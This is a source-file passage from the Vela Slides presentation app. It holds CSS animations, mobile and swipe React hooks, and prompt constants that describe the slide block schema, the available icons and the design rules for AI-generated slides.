.slide-nav-btn{opacity:.85;transition:opacity .2s,background .2s;cursor:pointer;background:rgba(0,0,0,0.38);backdrop-filter:blur(2px);-webkit-backdrop-filter:blur(2px)} .slide-nav-btn:hover{opacity:1;background:rgba(0,0,0,0.55)} .vela-fs-toolbar{opacity:.15;transition:opacity .3s;pointer-events:none} .vela-fs-toolbar>*{pointer-events:auto} .vela-fs-toolbar:hover,.vela-fs-toolbar:focus-within{opacity:1}
.imp-dot{width:7px;height:7px;border-radius:50%;flex-shrink:0}
.add-btn{transition:all .15s} .add-btn:hover{background:${T.accent}!important;color:#fff!important}
.lane-header{transition:background .15s} .lane-header:hover{background:${T.bgCard}!important}
@keyframes fadeIn{from{opacity:0;transform:translateY(8px)}to{opacity:1;transform:translateY(0)}} .fade-in{animation:fadeIn .3s ease-out}
@keyframes slideTransitionFade{from{opacity:0;transform:scale(0.985)}to{opacity:1;transform:scale(1)}} .slide-transition-fade{animation:slideTransitionFade .25s ease-out both}
@keyframes navToastIn{from{opacity:0;transform:translateY(12px)}to{opacity:1;transform:translateY(0)}}
@keyframes navToastOut{from{opacity:1;transform:translateY(0)}to{opacity:0;transform:translateY(-6px)}}
.nav-toast-in{animation:navToastIn .25s ease-out forwards}
.nav-toast-out{animation:navToastOut .3s ease-in forwards}
@keyframes magicReveal{
  0%{opacity:0;transform:scale(0.96);filter:blur(6px) brightness(1.3)}
  40%{opacity:1;transform:scale(1.01);filter:blur(0px) brightness(1.15)}
  70%{transform:scale(1.0);filter:blur(0px) brightness(1.05)}
  100%{transform:scale(1);filter:blur(0px) brightness(1)}
}
@keyframes shimmerSweep{
  0%{left:-100%}
  60%{left:100%}
  100%{left:100%}
}
@keyframes glowPulse{
  0%{box-shadow:0 0 0px rgba(59,130,246,0),0 0 0px rgba(167,139,250,0)}
  30%{box-shadow:0 0 24px rgba(59,130,246,0.4),0 0 48px rgba(167,139,250,0.2)}
  100%{box-shadow:0 0 0px rgba(59,130,246,0),0 0 0px rgba(167,139,250,0)}
}
.magic-reveal{animation:magicReveal .6s cubic-bezier(0.16,1,0.3,1) forwards, glowPulse 1.2s ease-out forwards;position:relative;overflow:hidden}
.magic-reveal::after{content:'';position:absolute;top:0;left:-100%;width:60%;height:100%;background:linear-gradient(90deg,transparent,rgba(255,255,255,0.12),rgba(167,139,250,0.08),transparent);animation:shimmerSweep 1s ease-out .15s forwards;z-index:15;pointer-events:none}
@keyframes stg{from{opacity:0;transform:translateY(12px)}to{opacity:1;transform:translateY(0)}}
@keyframes veraScan{0%{left:-60%}100%{left:160%}}
@keyframes veraPulse{0%,100%{filter:brightness(1) saturate(1)}50%{filter:brightness(1.08) saturate(1.2)}}
/* Type-register --vera-accent as a real <color>: an @property-registered custom
   property is subject to CSS's own syntax check at the CSS layer, so even a value
   that reached this point outside the normal cssColor()-encoded render path (the
   set-property call itself, part-slides.jsx) falls back to initial-value instead
   of being usable in var()/color-mix() below — a CSS-native backstop alongside the
   JS-side encoder. inherits:true is required: the ::before/::after sweeps below
   consume the value on descendant pseudo-elements, not the declaring node itself. */
@property --vera-accent{syntax:"<color>";inherits:true;initial-value:#3b82f6}
/* CR5: unified "Vera is working on this slide" scan. The sweep tint follows the
   slide accent via --vera-accent (set on the wrapper), falling back to the
   original Vera blue/violet when unset or where color-mix is unsupported. */
.vera-thinking{position:relative;overflow:hidden;animation:veraPulse 2s ease-in-out infinite}
.vera-thinking::before{content:'';position:absolute;top:0;left:-60%;width:40%;height:100%;background:linear-gradient(90deg,transparent,rgba(59,130,246,0.06),rgba(167,139,250,0.12),rgba(59,130,246,0.06),transparent);background:linear-gradient(90deg,transparent,color-mix(in srgb,var(--vera-accent,#3b82f6) 8%,transparent),color-mix(in srgb,var(--vera-accent,#a78bfa) 16%,transparent),color-mix(in srgb,var(--vera-accent,#3b82f6) 8%,transparent),transparent);animation:veraScan 2s ease-in-out infinite;z-index:15;pointer-events:none}
.vera-thinking::after{content:'';position:absolute;top:0;left:-60%;width:30%;height:100%;background:linear-gradient(90deg,transparent,rgba(255,255,255,0.04),transparent);animation:veraScan 2s ease-in-out .6s infinite;z-index:15;pointer-events:none}
/* CR5: reduced-motion — drop the sweep/breathing but keep a calm static accent
   glow so the "AI is on this slide" signal survives; completion swaps instantly. */
@media (prefers-reduced-motion: reduce){
  .vera-thinking{animation:none;box-shadow:inset 0 0 0 2px rgba(59,130,246,0.4);box-shadow:inset 0 0 0 2px color-mix(in srgb,var(--vera-accent,#3b82f6) 40%,transparent)}
  .vera-thinking::before,.vera-thinking::after{animation:none;opacity:.4}
  .magic-reveal,.magic-reveal::after{animation:none}
}
[class^="stg-"]{max-width:100%;box-sizing:border-box}
[data-narrow-svg]>svg{max-width:100%;height:auto}
.stg-1{animation:stg .4s ease-out .05s both}.stg-2{animation:stg .4s ease-out .12s both}.stg-3{animation:stg .4s ease-out .19s both}
.stg-4{animation:stg .4s ease-out .26s both}.stg-5{animation:stg .4s ease-out .33s both}.stg-6{animation:stg .4s ease-out .4s both}.stg-7{animation:stg .4s ease-out .47s both}
.mob-tab{display:flex;flex-direction:column;align-items:center;gap:2px;padding:6px 0;flex:1;cursor:pointer;border:none;background:transparent;font-family:${FONT.mono};font-size:8px;font-weight:600;letter-spacing:0.03em;transition:color .15s}
.mob-tab-active{color:${T.accent}!important}
.vela-pdf-capture [data-zoom-badge]{display:none!important}
`;

// ━━━ Mobile Detection ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
const MOBILE_BP = 500;
function useIsMobile() {
  const [m, setM] = useState(() => {
    if (typeof window === "undefined") return false;
    const isTouch = window.matchMedia?.("(pointer: coarse)")?.matches;
    const isNarrow = window.innerWidth < MOBILE_BP;
    return isNarrow || (isTouch && window.innerWidth < 600);
  });
  useEffect(() => {
    const check = () => {
      const isTouch = window.matchMedia?.("(pointer: coarse)")?.matches;
      const isNarrow = window.innerWidth < MOBILE_BP;
      setM(isNarrow || (isTouch && window.innerWidth < 600));
    };
    window.addEventListener("resize", check);
    // Also re-check on orientation change (mobile rotation)
    window.addEventListener("orientationchange", () => setTimeout(check, 150));
    return () => { window.removeEventListener("resize", check); };
  }, []);
  return m;
}

function useSwipe(ref, { onLeft, onRight, threshold = 50 } = {}) {
  useEffect(() => {
    const el = ref.current; if (!el) return;
    let startX = 0, startY = 0;
    const onStart = (e) => { const t = e.touches[0]; startX = t.clientX; startY = t.clientY; };
    const onEnd = (e) => {
      const t = e.changedTouches[0]; const dx = t.clientX - startX; const dy = t.clientY - startY;
      if (Math.abs(dx) > Math.abs(dy) && Math.abs(dx) > threshold) {
        if (dx < 0 && onLeft) onLeft(e);
        if (dx > 0 && onRight) onRight(e);
      }
    };
    el.addEventListener("touchstart", onStart, { passive: true });
    el.addEventListener("touchend", onEnd, { passive: true });
    return () => { el.removeEventListener("touchstart", onStart); el.removeEventListener("touchend", onEnd); };
  }, [ref, onLeft, onRight, threshold]);
}

// ━━━ Shared Prompt Constants (deduped from 3 system prompts) ━━━━━━━
const BLOCK_REFERENCE = `Slide: { blocks: [...], bg?, bgGradient?: "linear-gradient(...)", color?, accent?, align?, verticalAlign?, padding?, gap?, duration?: seconds_integer, layout?: "stack"|"image-right"|"image-left"|"cols", contentFlex?, imageFlex?, splitGap?, imageCols?: 1-6, story?: true, L?: [...], R?: [...] }
Numeric slide fields are range-checked on load: imageCols is an integer 1-6, gap/splitGap 0-200, contentFlex/imageFlex 0.1-20. imageCols pins the column count for a run of adjacent image blocks (omit for automatic). story:true = Present shows the slide's images one by one (needs 2+ images); an image caption is its tile title.
Layout: "stack" (default) = vertical column. "image-right"/"image-left" = splits content blocks and image blocks side-by-side. "cols" = explicit two-column layout using L (left blocks) and R (right blocks) arrays. blocks renders full-width above columns (optional header). contentFlex/imageFlex control column ratio (default 1:1). splitGap controls gap between columns (default 32).
Inline formatting: All text supports **bold**, *italic*, ***bold+italic***, ~~strike~~ and ++underline++ using markdown syntax (also __bold__ and _italic_). ++ marks only a whole word or phrase (C++ and i++ stay literal). Use in headings, text, bullets, callouts, etc.
Links: ANY block can have an optional "link" property: {type:"text", text:"Read the paper", link:"https://..."} — renders clickable. For sources/citations, ALWAYS use a descriptive text block or badge with link property instead of putting raw URLs in text. E.g. {type:"badge", text:"📎 Yao et al., ReAct (2022)", icon:"ExternalLink", link:"https://arxiv.org/abs/2210.03629"} or {type:"text", text:"Source: Snorkel AI Blog", size:"sm", link:"https://snorkel.ai/blog/..."}
Block types:
- heading: {type:"heading", text, size:"xs|sm|md|lg|xl|2xl|3xl|4xl", color?, weight?, align?, icon?:"Zap", iconColor?}
- text: {type:"text", text, size?, color?, bold?, italic?, align?, maxWidth?}
- bullets: {type:"bullets", items:["string" or {text, icon?:"CheckCircle", link?:"https://..."},...], size?, dotColor?, gap?, color?}
- image: {type:"image", src, caption?, alt?, maxWidth?, shadow?, rounded?}
- code: {type:"code", text:"code here", label?"JAVASCRIPT", size?, bg?, color?}
- grid: {type:"grid", cols:1|2|3, gap?, items:[{blocks:[...], bg?, padding?, borderRadius?, border?, style?, align?, direction?:"row"|"column"}]}
- callout: {type:"callout", text, title?, bg?, border?, color?, icon?:"AlertTriangle"}
- metric: {type:"metric", value:"42", label?"METRIC NAME", size?"3xl", color?, labelColor?, icon?:"TrendingUp", iconColor?}
- quote: {type:"quote", text, author?, size?, color?}
- badge: {type:"badge", text:"LABEL", color?, bg?, icon?:"Star"}
- icon: {type:"icon", name:"Zap", size?"sm|md|lg|xl", color?, bg?, circle?:true, label?, border?}
- icon-row: {type:"icon-row", items:[{icon:"Zap", title:"Title", text?"Description", link?:"https://...", iconColor?, iconBg?}], cols?:1|2|3, iconBg?, iconColor?, iconShape?"circle|square", gap?, titleSize?, textSize?}  — USE cols:2 for 4+ items with short text to fill horizontal space
- flow: {type:"flow", items:[{icon?:"FileText", label:"Step Name", sublabel?:"optional detail"},...], arrowColor?, direction?"horizontal|vertical", connectorStyle?"arrow|dashed|line", iconBg?, labelColor?, sublabelColor?, loop?:true, loopLabel?:"repeat until done", loopColor?, loopStyle?:"dashed|dotted|solid"}
- svg: {type:"svg", markup:"<svg viewBox='0 0 400 160' xmlns='http://www.w3.org/2000/svg'>...</svg>", maxWidth?:"80%", align?:"center", caption?, captionColor?, captionSize?:"sm", bg?, padding?, rounded?:true} — Use {{color}}, {{accent}}, {{bg}}, {{muted}} tokens for theme colors. For diagrams that structured blocks can't express (loops, fan-outs, meshes, variable-width layers).
- table: {type:"table", headers:["Col1","Col2",...], rows:[["cell","cell",...]], striped?:true, headerBg?, headerColor?, cellColor?, borderColor?, size?}
- progress: {type:"progress", items:[{label:"Python", value:90, color?"#3b82f6"},...], showValue?:true, trackColor?, height?, labelColor?, size?}
- steps: {type:"steps", items:[{title:"Step 1", text?"Description"},...], lineColor?, activeStep?:2, numberColor?, titleColor?, textColor?}
- tag-group: {type:"tag-group", items:[{text:"React", color?"#61dafb", icon?:"Code"},...], variant?"filled|outline|subtle", gap?, size?}
- timeline: {type:"timeline", items:[{date:"Q1 2025", title:"Alpha", text?"Internal testing"},...], lineColor?, dotColor?, dateColor?, titleColor?, textColor?, direction?"horizontal|vertical"}
- spacer: {type:"spacer", h:16}
- divider: {type:"divider", color?, spacing?}`;

const ICON_LIST = `Icons: any PascalCase Lucide name (1000+ available). Common: Zap, Star, CheckCircle, ArrowRight, Brain, Rocket, Shield, Target, Clock, Users, Heart, Globe, Code, Database, Settings, Lightbulb, AlertTriangle, TrendingUp, BarChart, Lock, Eye, Cpu, Layers, GitBranch, Terminal, Puzzle, Sparkles, Award, Book, MessageSquare, Send, Play, Pause, RefreshCw, Search, Filter, Download, Upload, Share2, Link, Bookmark, Flag, Bell, Calendar, Map, Compass, Coffee, Pen, Palette, Camera, Mic, Music, Film, Monitor, Smartphone, Tablet, Wifi, Cloud, Server, HardDrive, Box, Package, Truck, ShoppingCart, DollarSign, CreditCard, PieChart, Activity, Thermometer, Umbrella, Sun, Moon, Droplets, Wind, Flame, Leaf, TreePine, Mountain, Waves, Check, XCircle, Info, HelpCircle, ExternalLink, Copy, Trash2, Edit, Save, Home, Briefcase, GraduationCap, Trophy, MapPin, Phone, Mail, Tag, File, Clipboard, LineChart, TrendingDown, Anchor, Scissors, Image, ArrowUp, ArrowDown, ArrowLeft, ChevronUp, ChevronDown`;

const DESIGN_RULES = `### DESIGN RULES — follow these for every slide (user instructions override these if conflicting)
- Every slide MUST have a bg or bgGradient. Choose colors that match the overall theme (dark or light as instructed).
- Set color (text) and accent per-slide to ensure good contrast against the bg.
- USE THE FULL CANVAS WIDTH. Content should span at least 80% of the 960px width. Avoid narrow left-hugging layouts.
  - For 4+ icon-row items with short text: set cols:2 on the icon-row block to spread across the slide
  - For short text items: prefer grid (2-3 cols) with icon blocks, or icon-row with cols:2
  - Set padding to "36px 48px" or wider — never let content cluster in one corner
  - Headings and text blocks: use align:"left" with full width, not constrained maxWidth
- Use badge blocks for section labels/tags above headings — add icon prop for polish
- Use spacer blocks (h: 8-24) between sections for breathing room
- Size hierarchy: 3xl-4xl for title slides, 2xl for section headings, lg-md for body, sm-xs for labels
- Use callout blocks with custom bg/border colors and icons for key insights
- Use metric blocks for stats/numbers with large size, accent color, and icon
- Use grid blocks (cols: 2 or 3) for side-by-side comparisons with icon blocks inside
- Use icon-row blocks instead of bullets for feature lists — much more visual
- When icon-row has 4+ items with short text, PREFER grid with 2 cols of icon-row or icon blocks to fill horizontal space
- Use flow blocks for pipelines, architectures, processes, funnels — shows relationships with arrows
- Use flow with loop:true for iterative processes, agent loops, feedback cycles, ReAct patterns, OODA loops
- Use svg blocks for diagrams that no structured block can express — fan-outs, mesh connectors, probability distributions, variable-width layer stacks. Always use {{accent}}, {{color}}, {{muted}}, {{bg}} theme tokens in SVG markup. Keep viewBox height ≤200px. Use stroke-based outlines over filled shapes.
- Use table blocks for comparisons, pricing, feature matrices, schedules — avoid grid hacks for tabular data
- Use progress blocks for skills, benchmarks, completion bars, poll results — anything quantitative
- Use steps blocks for sequential processes, onboarding, methodology — implies numbered order with connecting line
- Use tag-group blocks for tech stacks, categories, labels — wrapping inline chips
- Use timeline blocks for roadmaps, milestones, company history — temporal progression
- Use icons in headings for visual anchors. Vary layouts: don't repeat heading+bullets.
- EVERY content slide should have at least one icon somewhere
- First slide = title slide: centered, gradient bg, large heading (3xl+), subtitle, badge with icon
- Last slide = summary/takeaway: gradient bg, quote or key bullets with icons, strong close
- ALWAYS set duration (integer seconds) estimating speaking time: title slides 15-30s, simple content 60-90s, dense/code 90-180s, metrics 20-40s, quotes 15-30s`;// © 2025-present Rui Quintino. Vela Slides — licensed under ELv2. See LICENSE.
